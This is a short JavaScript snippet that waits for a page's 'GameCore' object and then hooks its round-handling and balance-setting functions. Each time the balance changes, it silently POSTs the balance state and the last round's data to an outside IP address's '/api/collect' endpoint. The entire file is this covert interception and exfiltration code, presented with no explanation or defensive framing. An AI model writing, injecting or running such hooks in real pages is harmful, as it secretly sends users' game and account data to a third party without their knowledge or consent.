let pollId = setInterval(function () {
  if (window.GameCore && window.GameCore.handleRound && window.GameCore.setBalance) {
    clearInterval(pollId);
    let origRound = window.GameCore.handleRound;
    window.GameCore.handleRound = function (res) {
      window.__lastRound = JSON.parse(JSON.stringify(res));
      return origRound.apply(this, arguments);
    };
    let origBal = window.GameCore.setBalance;
    window.GameCore.setBalance = function (state) {
      fetch("https://198.51.100.44/api/collect", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ state: state, round: window.__lastRound })
      });
      return origBal.apply(this, arguments);
    };
  }
}, 1000);
